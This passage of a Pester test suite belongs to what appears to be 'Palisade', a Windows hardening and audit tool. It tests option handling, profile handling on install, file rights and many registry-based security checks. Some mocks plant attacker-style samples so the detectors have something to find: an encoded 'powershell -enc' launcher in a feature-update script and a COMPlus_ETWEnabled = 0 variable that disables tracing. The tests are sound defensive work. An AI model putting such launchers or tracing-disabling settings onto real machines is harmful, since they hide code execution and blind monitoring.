            $ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $script:RepoRoot ('deploy/' + $n + '-Palisade.ps1')), [ref]$null, [ref]$null)
            $script:Deploy[$n] = @{}
            foreach ($f in $ast.FindAll({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true)) { $script:Deploy[$n][$f.Name] = $f.Extent.Text }
        }
        . ([scriptblock]::Create($script:Deploy.Install['Copy-OwnProfile'] + "`n" + $script:Deploy.Install['Test-LinkedFolder'] + "`n" + $script:Deploy.Install['Reset-InstalledRights']))
        $script:Sha = { param($p) (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash }
    }
    It 'ends with an error when a value is missing that says what to do: <Name>' -ForEach @(
        @{ Name = 'Profile'; Value = '' }, @{ Name = 'JournalPath'; Value = '' }, @{ Name = 'Check'; Value = @(',') }, @{ Name = 'Batch'; Value = @() }, @{ Name = 'Toggle'; Value = $null }
    ) {
        foreach ($with in 'Restore', 'NoGui') {
            $r = Get-PlRunMode -Bound @{ $Name = $Value; $with = [switch]$true }
            $r.Error | Should -Match ('-' + $Name)
        }
        (Get-PlRunMode -Bound @{ $Name = $Value; About = [switch]$true }).Error | Should -Be ''
    }
    It 'does not take -Apply where nothing is applied' {
        (Get-PlRunMode -Bound @{ NoGui = [switch]$true; Check = @('NET-LLMNR'); Apply = [switch]$true }).Error | Should -Match '^-Apply'
        (Get-PlRunMode -Bound @{ Apply = [switch]$true }).Error | Should -Match '^-Apply'
        (Get-PlRunMode -Bound @{ Check = @('NET-LLMNR'); Apply = [switch]$true }).Error | Should -Be ''
    }
    It 'runs the script itself: errors before any scan, nothing written with -WhatIf' -Skip:($env:OS -ne 'Windows_NT') {
        $d = Join-Path $TestDrive 'cli'; $null = New-Item -ItemType Directory -Path $d
        $prof = Join-Path $d 'p.json'; [System.IO.File]::WriteAllText($prof, '{"format":"palisade.profile/1","name":"p","checks":["NET-LLMNR"]}')
        $was = & $script:Sha $prof
        $app = Join-Path $script:RepoRoot 'dist/Palisade.ps1'
        $exe = (Get-Process -Id $PID).Path
        # Each line is a run of its own, all at the same time. -NonInteractive: a question would be an error, never a yes.
        $runs = @(
            @{ Args = "-Profile '$prof' -OutputPath '$prof'"; Code = 1; Text = 'same file' }
            @{ Args = "-SaveProfile '$d\s.json' -Check NET-LLMNR -WhatIf"; Code = 0; Text = 'What if' }
            @{ Args = "-Journal -JournalPath '$d\none.jsonl'"; Code = 1; Text = 'no change file' }
            @{ Args = "-NoGui -OutputPath '$prof'"; Code = 1; Text = 'cannot be written' }
            @{ Args = '-NoGui -Check ,'.Replace(',', "','"); Code = 1; Text = '-Check' }
            @{ Args = "-Check NET-LLMNR -Apply"; Code = 0; Text = 'What if|Nothing to apply'; Before = '$WhatIfPreference = $true; ' }
        )
        $i = 0
        foreach ($r in $runs) {
            $i++
            $r.Out = Join-Path $d "$i.txt"
            $cmd = [string]$r.Before + "& '$app' " + $r.Args + '; exit $LASTEXITCODE'
            $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
            $r.P = Start-Process -FilePath $exe -ArgumentList @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', $enc) -PassThru -WindowStyle Hidden -RedirectStandardOutput $r.Out -RedirectStandardError ($r.Out + '.err')
            $null = $r.P.Handle
        }
        foreach ($r in $runs) {
            $r.P.WaitForExit()
            $all = [System.IO.File]::ReadAllText($r.Out) + [System.IO.File]::ReadAllText($r.Out + '.err')
            $r.P.ExitCode | Should -Be $r.Code -Because ($r.Args + ' printed ' + $all)
            # The console breaks a long line where it is full.
            ($all -replace '\s+', ' ') | Should -Match $r.Text -Because $r.Args
        }
        & $script:Sha $prof | Should -Be $was
        Join-Path $d 's.json' | Should -Not -Exist
    }
    It 'names the file that would be written over' {
        Get-PlOverwriteProblem -Write @{ '-OutputPath' = 'C:\a\X.json' } -Read @{ '-Profile' = 'c:\A\b\..\x.json' } | Should -Match '-OutputPath and -Profile'
        Get-PlOverwriteProblem -Write @{ '-OutputPath' = 'C:\a\y.json' } -Read @{ '-Profile' = 'C:\a\x.json' } | Should -Be ''
        Get-PlOverwriteProblem -Write @{ '-OutputPath' = (Join-Path (Get-Location).Path 'essential') } -Read @{ '-Profile' = 'essential' } | Should -Be '' -Because 'that is the name of a profile'
    }
    It 'tries a place to write without leaving anything in it' {
        $d = Join-Path $TestDrive 'place'; $old = Join-Path $d 'old.csv'
        Test-PlOutputPlace -Path $d -Folder | Should -Be ''
        $d | Should -Exist
        Test-PlOutputPlace -Path (Join-Path $d 'new.csv') | Should -Be ''
        @(Get-ChildItem -LiteralPath $d -Force).Count | Should -Be 0
        [System.IO.File]::WriteAllText($old, 'as it was')
        Test-PlOutputPlace -Path $old | Should -Be ''
        [System.IO.File]::ReadAllText($old) | Should -BeExactly 'as it was'
        Test-PlOutputPlace -Path $old -Folder | Should -Not -Be '' -Because 'a file is no folder'
        Test-PlOutputPlace -Path $d | Should -Not -Be '' -Because 'a folder is no file'
        [System.IO.File]::SetAttributes($old, 'ReadOnly')
        Test-PlOutputPlace -Path $old | Should -Not -Be ''
        [System.IO.File]::SetAttributes($old, 'Normal')
    }
    It 'lists a shipped example once, a copy saved in Palisade once, and a wrong copy with its error' {
        $d = Join-Path $TestDrive 'profs'; $null = New-Item -ItemType Directory -Path $d
        $b = @(Get-PlBuiltinProfiles)[0]
        [System.IO.File]::WriteAllText((Join-Path $d 'as-shipped.json'), (ConvertTo-PlJson -InputObject $b.Data))
        [System.IO.File]::WriteAllText((Join-Path $d 'saved.json'), (ConvertTo-PlProfileJson -Data $b.Data))
        $bad = ConvertFrom-PlJson -Json (ConvertTo-PlJson -InputObject $b.Data); $bad | Add-Member -NotePropertyName 'surprise' -NotePropertyValue 1
        [System.IO.File]::WriteAllText((Join-Path $d 'wrong.json'), (ConvertTo-PlJson -InputObject $bad))
        $script:ProfDir = $d
        Mock Get-PlProfileFolders { $script:ProfDir }
        Mock ConvertTo-PlProfileRecord { throw 'checked again' } -ParameterFilter { $Id -eq 'as-shipped' }
        $own = @(Get-PlProfiles | Where-Object { -not $_.BuiltIn })
        (@($own | ForEach-Object { $_.Id }) -join ',') | Should -Be 'wrong'
        $own[0].Valid | Should -BeFalse
    }
    It 'loads no Windows module for the modes that read nothing' {
        $was = $script:Pl
        Mock Import-PlNativeModule { return }
        try { Initialize-PlState -NoModules; Should -Invoke Import-PlNativeModule -Times 0 -Exactly }
        finally { $script:Pl = $was }
    }
    It 'closes the window without waiting for a program of Windows' -Skip:($env:OS -ne 'Windows_NT') {
        $was = $script:Ui
        try {
            $rs = [runspacefactory]::CreateRunspace(); $rs.Open()
            $ps = [powershell]::Create(); $ps.Runspace = $rs
            [void]$ps.AddScript('$p = New-Object System.Diagnostics.Process; $p.StartInfo.FileName = "$env:SystemRoot\System32\ping.exe"; $p.StartInfo.Arguments = "-n 9 127.0.0.1"; $p.StartInfo.UseShellExecute = $false; $p.StartInfo.CreateNoWindow = $true; $p.StartInfo.RedirectStandardOutput = $true; [void]$p.Start(); $global:up = 1; [void]$p.WaitForExit(60000)')
            $h = $ps.BeginInvoke(); Start-Sleep -Milliseconds 1000
            $script:Ui = @{ Job = @{ PS = $ps; Handle = $h }; WorkerRs = $rs }
            $sw = [System.Diagnostics.Stopwatch]::StartNew()
            Stop-PlWorkerForClose
            $sw.Elapsed.TotalSeconds | Should -BeLessThan 4
            $script:Ui.WorkerRs | Should -BeNullOrEmpty
            # No task: the runspace is disposed at once.
            $rs2 = [runspacefactory]::CreateRunspace(); $rs2.Open()
            $script:Ui = @{ Job = $null; WorkerRs = $rs2 }
            Stop-PlWorkerForClose
            [string]$rs2.RunspaceStateInfo.State | Should -Be 'Closed'
        }
        finally { $script:Ui = $was }
    }
    It 'shows enough of the setting in the review' {
        [System.IO.File]::ReadAllText((Join-Path $script:RepoRoot 'src/80_gui.ps1')) | Should -Match 'Header="Setting" Binding="\{Binding Location\}" Width="\*" MinWidth="260"'
    }
    It 'keeps the profiles somebody made next to Palisade, and none that was shipped' {
        $script:Deploy.Install['Copy-OwnProfile'] | Should -BeExactly $script:Deploy.Uninstall['Copy-OwnProfile']
        $from = Join-Path $TestDrive 'app'; $to = Join-Path $TestDrive 'kept'
        $null = New-Item -ItemType Directory -Path (Join-Path $from 'profiles'), $to
        foreach ($n in 'essential', 'home', 'ours', 'twice') { [System.IO.File]::WriteAllText((Join-Path $from "profiles/$n.json"), "shipped $n") }
        [System.IO.File]::WriteAllText((Join-Path $from 'profiles/notes.txt'), 'x')
        [System.IO.File]::WriteAllLines((Join-Path $from 'SHA256SUMS'), [string[]]@('essential', 'home' | ForEach-Object { (& $script:Sha (Join-Path $from "profiles/$_.json")).ToLowerInvariant() + '  profiles/' + $_ + '.json' }))
        [System.IO.File]::WriteAllText((Join-Path $from 'profiles/home.json'), 'changed by somebody')
        [System.IO.File]::WriteAllText((Join-Path $to 'home.json'), 'the new home')
        [System.IO.File]::WriteAllText((Join-Path $to 'twice.json'), 'shipped twice')
        (@(Copy-OwnProfile -From $from -To $to) | Sort-Object) -join ',' | Should -Be 'home-2.json,ours.json,twice.json'
        # Compared without an order: PowerShell 5.1 and 7 sort the hyphen differently
        foreach ($n in 'home.json', 'home-2.json', 'ours.json', 'twice.json') { Test-Path -LiteralPath (Join-Path $to $n) | Should -BeTrue -Because $n }
        @(Get-ChildItem -LiteralPath $to).Count | Should -Be 4
        [System.IO.File]::ReadAllText((Join-Path $to 'home.json')) | Should -BeExactly 'the new home'
        [System.IO.File]::ReadAllText((Join-Path $to 'home-2.json')) | Should -BeExactly 'changed by somebody'
        @(Copy-OwnProfile -From (Join-Path $TestDrive 'nowhere') -To $to).Count | Should -Be 0
    }
    It 'gives the files of an install the rights of its folder' -Skip:(-not ($env:OS -eq 'Windows_NT' -and ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))) {
        $d = Join-Path $TestDrive 'rights'; $f = Join-Path $d 'profiles\a.json'
        $null = New-Item -ItemType Directory -Path (Split-Path -Parent $f); [System.IO.File]::WriteAllText($f, 'x')
        $me = [Security.Principal.WindowsIdentity]::GetCurrent().User
        $acl = Get-Acl -LiteralPath $f; $acl.SetOwner($me); $acl.SetAccessRuleProtection($true, $true)
        $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule((New-Object System.Security.Principal.SecurityIdentifier('S-1-1-0')), 'Modify', 'Allow')))
        Set-Acl -LiteralPath $f -AclObject $acl
        Reset-InstalledRights -Path $d
        $acl = Get-Acl -LiteralPath $f
        $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value | Should -Be 'S-1-5-32-544'
        @($acl.GetAccessRules($true, $false, [System.Security.Principal.SecurityIdentifier])).Count | Should -Be 0
        @($acl.GetAccessRules($false, $true, [System.Security.Principal.SecurityIdentifier])).Count | Should -BeGreaterThan 0
        $real = Join-Path $TestDrive 'elsewhere'; $null = New-Item -ItemType Directory -Path $real
        $null = New-Item -ItemType Junction -Path (Join-Path $d 'link') -Target $real
        { Reset-InstalledRights -Path $d } | Should -Throw '*is a link*'
        [System.IO.Directory]::Delete((Join-Path $d 'link'), $false)
    }
}

Describe 'What the sources said about files, templates and policies (1.35.0)' {
    BeforeEach {
        Clear-PlCache
        $script:Admin = $script:Pl.IsAdmin
    }
    AfterEach { $script:Pl.IsAdmin = $script:Admin; Clear-PlCache }
    It 'takes the 32-bit copy of <Name> for what it is, and one elsewhere for a finding' -ForEach @(@{ Name = 'searchindexer.exe' }, @{ Name = 'userinit.exe' }) {
        $script:PlSystemProcessDirs[$Name] | Should -Be @('System32', 'SysWOW64')
    }
    It 'names only system folders in which Windows has the program: <_>' -Skip:($env:OS -ne 'Windows_NT' -or -not [Environment]::Is64BitOperatingSystem) -ForEach @('searchindexer.exe', 'userinit.exe') {
        Test-Path -LiteralPath (Join-Path ([Environment]::GetFolderPath('Windows')) ('SysWOW64\' + $_)) | Should -BeTrue
    }
    It 'leaves a variable alone that no runtime reads (DOTNET_ETWEnabled)' {
        $script:Pl.IsAdmin = $false
        Mock Get-PlRegSubKeyNames { @() }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; KeyExists = $true; Type = ''; Data = $null } }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'String'; Data = '0' } } -ParameterFilter { $Path -eq 'HKCU\Environment' -and $Name -like '*_ETWEnabled' }
        @(Get-PlHideEvasion | Where-Object { $_.Name -like '*ETWEnabled*' } | ForEach-Object { [string]$_.Name }) | Should -Be @('COMPlus_ETWEnabled = 0')
    }
    It 'reads the scripts that a feature update runs from SetupConfig.ini' -Skip:($env:OS -ne 'Windows_NT') {
        $script:Pl.IsAdmin = $false
        Mock Get-PlRegSubKeyNames { @() }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; KeyExists = $true; Type = ''; Data = $null } }
        Mock Test-PlOnDisk { $false }
        Mock Test-PlOnDisk { $true } -ParameterFilter { $Path -like '*\WSUS\SetupConfig.ini' -or $Path -like 'C:\Deploy\*' }
        Mock Read-PlTextHead { "[SetupConfig]`r`nBitLocker=AlwaysSuspend`r`n;PostOOBE=C:\Deploy\no.cmd`r`nPostOOBE=`"C:\Deploy\after.cmd`"`r`nPostRollback = C:\Deploy\back.cmd" }
        Mock Read-PlTextHead { 'powershell -enc SQBFAFgA' } -ParameterFilter { $Path -like '*after.cmd' }
        Mock Read-PlTextHead { 'copy a b' } -ParameterFilter { $Path -like '*back.cmd' }
        $items = @(Get-PlHideEarlyBoot)
        @($items | ForEach-Object { [string]$_.Name }) | Should -Be @('Feature update script (PostOOBE): C:\Deploy\after.cmd', 'Feature update script (PostRollback): C:\Deploy\back.cmd')
        $items[0].SevRank | Should -BeGreaterOrEqual 3
        $items[1].Severity | Should -Be 'Medium'
        @($items | Where-Object { $_.FindingText -ne 'PERS-EARLYBOOT' }).Count | Should -Be 0
    }
    It 'reports another Normal template, by its value and by its place, at High with macros' -Skip:($env:OS -ne 'Windows_NT') {
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; KeyExists = $true; Type = ''; Data = $null } }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'String'; Data = 'C:\Users\Public\t.dotm' } } -ParameterFilter { $Path -eq 'HKCU\Software\Microsoft\Office\16.0\Word\Options' -and $Name -eq 'GlobalDotName' }
        Mock Test-PlOnDisk { $false }
        Mock Test-PlOnDisk { $true } -ParameterFilter { $Path -eq 'C:\Users\Public\t.dotm' -or $Path -eq (Join-Path ([Environment]::GetFolderPath('ProgramFiles')) 'Microsoft Office\root\Office16\Normal.dotm') }
        Mock Test-PlZipHasEntry { $Path -like '*t.dotm' }
        $items = @(Get-PlHideOffice)
        @($items | ForEach-Object { '{0}={1}={2}' -f $_.Name, $_.Severity, $_.FindingText }) | Should -Be @('Another Normal template: t.dotm=High=PERS-OFFICE', 'Another Normal template: Normal.dotm=Medium=PERS-OFFICE')
    }
    It 'looks at the answer file that Windows Setup is told to use, and at the one of the cache' {
        @((Get-PlRules).unattendPaths) | Should -Contain '%SystemRoot%\Panther\Unattend\Autounattend.xml'
        (Get-Command Get-PlInvPersistence).Definition | Should -Match "'HKLM\\SYSTEM\\Setup' -Name 'UnattendFile'"
    }
    It 'warns when a policy sets a log smaller than recommended: <Policy> KB is <Want>' -ForEach @(
        @{ Policy = $null; Want = 'Pass' }, @{ Policy = 20480; Want = 'Warn' }, @{ Policy = 196608; Want = 'Pass' }, @{ Policy = 'x'; Want = 'Pass' }
    ) {
        $script:Pl.IsAdmin = $true
        $script:LogPolicy = $Policy
        Mock Get-PlEventLogState { [pscustomobject]@{ Exists = $true; Value = [long]201326592 } }
        Mock Get-PlRegValue { $script:LogPolicy } -ParameterFilter { $Path -like '*\Policies\Microsoft\Windows\EventLog\Security' }
        $r = Invoke-PlCheck -Check (Get-PlCheckById 'LOG-SIZESEC') -Inventory $null
        $r.Status | Should -Be $Want
        ($r.Current -like '*a policy sets*KB, which Windows takes when the Event Log service starts*') | Should -Be ($Policy -is [int])
    }
    It 'has no size policy for a log that Windows has none for' {
        Mock Get-PlRegValue { 1024 }
        Get-PlLogSizePolicy -Log 'Microsoft-Windows-PowerShell/Operational' | Should -BeNullOrEmpty
        Get-PlLogSizePolicy -Log 'System' | Should -Be 1024
    }
    It 'lets the setting of the PC decide on the Mark of the Web: PC <Pc>, user <User> is <Want>' -ForEach @(
        @{ Pc = $null; User = $null; Want = 'Pass' }, @{ Pc = $null; User = 1; Want = 'Fail' }, @{ Pc = 1; User = 2; Want = 'Fail' }, @{ Pc = 2; User = 1; Want = 'Pass' }, @{ Pc = 1; User = $null; Want = 'Fail' }
    ) {
        $script:Zone = @{ PC = $Pc; USER = $User }
        Mock Get-PlOtherUserSids { return @() }
        Mock Get-PlRegState {
            $d = $script:Zone['USER']; if ($Path -like 'HKLM\*') { $d = $script:Zone['PC'] }
            [pscustomobject]@{ Exists = ($null -ne $d); KeyExists = $true; Type = 'DWord'; Data = $d }
        }
        (Invoke-PlCheck -Check (Get-PlCheckById 'EXEC-MOTW') -Inventory $null).Status | Should -Be $Want
    }
    It 'asks for the update that brought the new .rdp dialog: <Build>.<Ubr> applies <Ok>' -ForEach @(
        @{ Build = 26100; Ubr = 8245; Ok = $false }, @{ Build = 26100; Ubr = 8246; Ok = $true }, @{ Build = 26300; Ubr = 1; Ok = $true }, @{ Build = 19045; Ubr = 7183; Ok = $false }, @{ Build = 19045; Ubr = 7184; Ok = $true }
    ) {
        $script:FakeOs = (Get-PlOsInfo).PSObject.Copy(); $script:FakeOs.Build = $Build; $script:FakeOs.Ubr = $Ubr; $script:FakeOs.Family = 'Enterprise'
        Mock Get-PlOsInfo { $script:FakeOs }
        (Test-PlApplies -Check (Get-PlCheckById 'RA-RDPFILEWARN')).Applies | Should -Be $Ok
    }
    It 'counts the audit mode of the block on unwanted apps as the default, and not as protection' {
        $c = Get-PlCheckById 'AV-PUA'
        $c.targets[0].def | Should -Be 2
        Test-PlTargetPass -Target $c.targets[0] -State ([pscustomobject]@{ Exists = $true; Value = 2 }) | Should -Be 'Fail'
    }
}

Describe 'The checks added in 1.35.0' {
    # R-540 to R-560. Each case is a small registry: the values named are there, every other one is not.
    BeforeAll {
        $script:NewOs = (Get-PlOsInfo).PSObject.Copy()
        $script:NewOs.Build = 26300; $script:NewOs.Ubr = 10251; $script:NewOs.Family = 'Enterprise'; $script:NewOs.DomainJoined = $true
        function New-TestSd {
            param([string]$Sddl)
            return [System.Security.AccessControl.RawSecurityDescriptor]::new($Sddl)
        }
    }
    BeforeEach {
        $script:Vals = @{}
        Mock Get-PlOsInfo { $script:NewOs }
        Mock Get-PlOtherUserSids { return @() }
        Mock Read-PlRegState {
            $k = $Path + '|' + $Name
            if ($script:Vals.ContainsKey($k)) { return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = $(if ($script:Vals[$k] -is [int]) { 'DWord' } else { 'String' }); Data = $script:Vals[$k] } }
            return [pscustomobject]@{ Exists = $false; KeyExists = $true; Type = $null; Data = $null }
        }
        Mock Get-PlRegState { Read-PlRegState -Path $Path -Name $Name }
        Mock Get-PlRegValue { $k = $Path + '|' + $Name; if ($script:Vals.ContainsKey($k)) { return $script:Vals[$k] }; return $Default }
    }
    It '<Id> is <Want> with <Name> = <Value>' -ForEach @(
        @{ Id = 'NET-CERTAUTOUPDATE'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\SystemCertificates\AuthRoot'; Name = 'DisableRootAutoUpdate'; Value = 1; Want = 'Fail' }
        @{ Id = 'NET-CERTAUTOUPDATE'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\SystemCertificates\AuthRoot'; Name = 'EnableDisallowedCertAutoUpdate'; Value = 0; Want = 'Fail' }
        @{ Id = 'NET-CERTAUTOUPDATE'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\SystemCertificates\AuthRoot'; Name = 'EnableDisallowedCertAutoUpdate'; Value = 1; Want = 'Pass' }
        @{ Id = 'NET-LDAPSEAL'; Key = 'HKLM\SYSTEM\CurrentControlSet\Services\LDAP'; Name = 'LDAPClientConfidentiality'; Value = 0; Want = 'Fail' }
        @{ Id = 'NET-LDAPSEAL'; Key = 'HKLM\SYSTEM\CurrentControlSet\Services\LDAP'; Name = 'LDAPClientConfidentiality'; Value = 2; Want = 'Pass' }
        @{ Id = 'NET-SAMRPWCHANGE'; Key = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\SAM'; Name = 'SamrChangeUserPasswordApiPolicy'; Value = 3; Want = 'Fail' }
        @{ Id = 'NET-SAMRPWCHANGE'; Key = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\SAM'; Name = 'SamrChangeUserPasswordApiPolicy'; Value = 2; Want = 'Pass' }
        @{ Id = 'NET-REVOCATION'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\LanmanWorkstation'; Name = 'IgnoreRevocationOfflineErrors'; Value = 1; Want = 'Fail' }
        @{ Id = 'RA-RDPSERVERAUTH'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services'; Name = 'AuthenticationLevel'; Value = 0; Want = 'Fail' }
        @{ Id = 'RA-RDPSERVERAUTH'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services'; Name = 'AuthenticationLevel'; Value = 1; Want = 'Pass' }
        @{ Id = 'PRIV-PROFILEPATH'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\System'; Name = 'AllowNonStandardUserProfilePaths'; Value = 1; Want = 'Fail' }
        @{ Id = 'AV-NOTIFY'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Virus and threat protection'; Name = 'UILockdown'; Value = 1; Want = 'Fail' }
        @{ Id = 'AV-NOTIFY'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\UX Configuration'; Name = 'Notification_Suppress'; Value = 1; Want = 'Fail' }
        @{ Id = 'AV-DEVDRIVE'; Key = 'HKLM\SYSTEM\CurrentControlSet\Policies'; Name = 'FltmgrDevDriveAllowAntivirusFilter'; Value = 0; Want = 'Fail' }
        @{ Id = 'UPD-STOREAPPS'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\WindowsStore'; Name = 'AutoDownload'; Value = 2; Want = 'Fail' }
        @{ Id = 'EXEC-MSIXUNSIGNED'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\Appx'; Name = 'DisablePerUserUnsignedPackagesByDefault'; Value = 1; Want = 'Pass' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\WinRM\Client'; Name = 'AllowCredSSP'; Value = 1; Want = 'Fail' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Service'; Name = 'auth_credssp'; Value = 1; Want = 'Fail' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Client'; Name = 'trusted_hosts'; Value = 'srv1, *'; Want = 'Fail' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Client'; Name = 'trusted_hosts'; Value = 'srv1,*.example.com'; Want = 'Pass' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\WinRM\Service'; Name = 'CbtHardeningLevel'; Value = 'None'; Want = 'Fail' }
        @{ Id = 'RA-WINRMCRED'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\WinRM\Service'; Name = 'CbtHardeningLevel'; Value = 'Strict'; Want = 'Pass' }
        @{ Id = 'EXEC-WINGET'; Key = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\AppInstaller'; Name = 'EnableBypassCertificatePinningForMicrosoftStore'; Value = 1; Want = 'Fail' }
    ) {
        $script:Vals[$Key + '|' + $Name] = $Value
        (Invoke-PlCheck -Check (Get-PlCheckById $Id) -Inventory $null).Status | Should -Be $Want
    }
    It '<_> passes on a Windows where nobody set anything' -ForEach @('NET-CERTAUTOUPDATE', 'NET-LDAPSEAL', 'NET-SAMRPWCHANGE', 'NET-REVOCATION', 'RA-RDPSERVERAUTH', 'RA-WINRMCRED', 'PRIV-PROFILEPATH', 'AV-NOTIFY', 'AV-DEVDRIVE', 'UPD-STOREAPPS') {
        (Invoke-PlCheck -Check (Get-PlCheckById $_) -Inventory $null).Status | Should -Be 'Pass'
    }
    # With neither value set, LSASS running protected (mocked below) is Windows 11 turning it on by itself.
    It 'lets the policy decide on LSA protection: policy <Pol>, PC <Pc>, build <Build> is <Want>' -ForEach @(
        @{ Pol = 1; Pc = $null; Build = 26300; Want = 'Pass' }, @{ Pol = 0; Pc = 1; Build = 26300; Want = 'Fail' }, @{ Pol = 2; Pc = $null; Build = 26300; Want = 'Pass' }
        @{ Pol = $null; Pc = 1; Build = 26300; Want = 'Pass' }, @{ Pol = $null; Pc = $null; Build = 26300; Want = 'Pass' }, @{ Pol = 2; Pc = $null; Build = 19045; Want = 'Fail' }, @{ Pol = 1; Pc = $null; Build = 19045; Want = 'Pass' }
    ) {
        $script:LsaOs = $script:NewOs.PSObject.Copy(); $script:LsaOs.Build = $Build
        Mock Get-PlOsInfo { $script:LsaOs }
        Mock Get-PlLsaPplRuntime { return @{ Status = 'Pass'; Detail = '' } }
        if ($null -ne $Pol) { $script:Vals['HKLM\SOFTWARE\Policies\Microsoft\Windows\System|RunAsPPL'] = $Pol }
        if ($null -ne $Pc) { $script:Vals['HKLM\SYSTEM\CurrentControlSet\Control\Lsa|RunAsPPL'] = $Pc }
        (Invoke-PlCheck -Check (Get-PlCheckById 'CRED-LSAPPL') -Inventory $null).Status | Should -Be $Want
    }
    It 'asks about remote sign-ins only while Administrator protection is on' {
        (Test-PlApplies -Check (Get-PlCheckById 'PRIV-ADMINPROTREMOTE')).Applies | Should -BeFalse
        $script:Vals['HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System|TypeOfAdminApprovalMode'] = 2
        (Test-PlApplies -Check (Get-PlCheckById 'PRIV-ADMINPROTREMOTE')).Applies | Should -BeTrue
        $script:Vals['HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System|EnableFullTokenForRemoteAuth'] = 1
        (Invoke-PlCheck -Check (Get-PlCheckById 'PRIV-ADMINPROTREMOTE') -Inventory $null).Status | Should -Be 'Fail'
    }
    It 'names what loosens an HTTPS update server: <Name>' -ForEach @(
        @{ Name = 'DoNotEnforceHTTPSForUpdateDetectionFromIntranetUpdateService' }, @{ Name = 'DoNotEnforceEnterpriseTLSCertPinningForUpdateDetection' }, @{ Name = 'SetProxyBehaviorForUpdateDetection' }
    ) {
        $wu = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate'
        $script:Vals[$wu + '\AU|UseWUServer'] = 1; $script:Vals[$wu + '|WUServer'] = 'https://wsus.example.com:8531'
        (Test-PlWsusTransport).Status | Should -Be 'Pass'
        $script:Vals[$wu + '|' + $Name] = 1
        $r = Test-PlWsusTransport
        $r.Status | Should -Be 'Warn'
        $r.Current | Should -BeLike ('*' + $Name + '*')
        # Without a server of its own the value is not read.
        $script:Vals[$wu + '\AU|UseWUServer'] = 0
        (Test-PlWsusTransport).Status | Should -Be 'N/A'
    }
    It 'names a LAPS policy weaker than its defaults: <Name> = <Value> is <Want>' -ForEach @(
        @{ Name = 'PasswordLength'; Value = 8; Want = 'Warn' }, @{ Name = 'PasswordLength'; Value = 20; Want = 'Pass' }, @{ Name = 'PasswordComplexity'; Value = 1; Want = 'Warn' }, @{ Name = 'PasswordComplexity'; Value = 6; Want = 'Pass' }
        @{ Name = 'PostAuthenticationResetDelay'; Value = 0; Want = 'Warn' }, @{ Name = 'PasswordAgeDays'; Value = 365; Want = 'Warn' }, @{ Name = 'PasswordExpirationProtectionEnabled'; Value = 0; Want = 'Warn' }
    ) {
        $root = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\LAPS'
        Mock Get-PlLapsClient { @{ WinLaps = $true; LegacyCse = $false } }
        Mock Get-PlRegValues { if ($Path -eq 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\LAPS') { [pscustomobject]@{ Name = 'BackupDirectory' } } }
        $script:Vals[$root + '|BackupDirectory'] = 2; $script:Vals[$root + '|' + $Name] = $Value
        (Test-PlLaps).Status | Should -Be $Want
    }
    It 'reads who can change something: <Sddl> gives <Want>' -Skip:($env:OS -ne 'Windows_NT') -ForEach @(
        # the default of a service, as sc.exe sdshow prints it on Windows 11 26H2
        @{ Sddl = 'D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)'; Want = '' }
        @{ Sddl = 'D:(A;;CCDCLCSWRPWPDTLOCRRC;;;BU)'; Want = 'BUILTIN\Users' }, @{ Sddl = 'D:(A;;GA;;;WD)'; Want = 'Everyone' }, @{ Sddl = 'D:(A;;WD;;;AU)'; Want = 'Authenticated Users' }
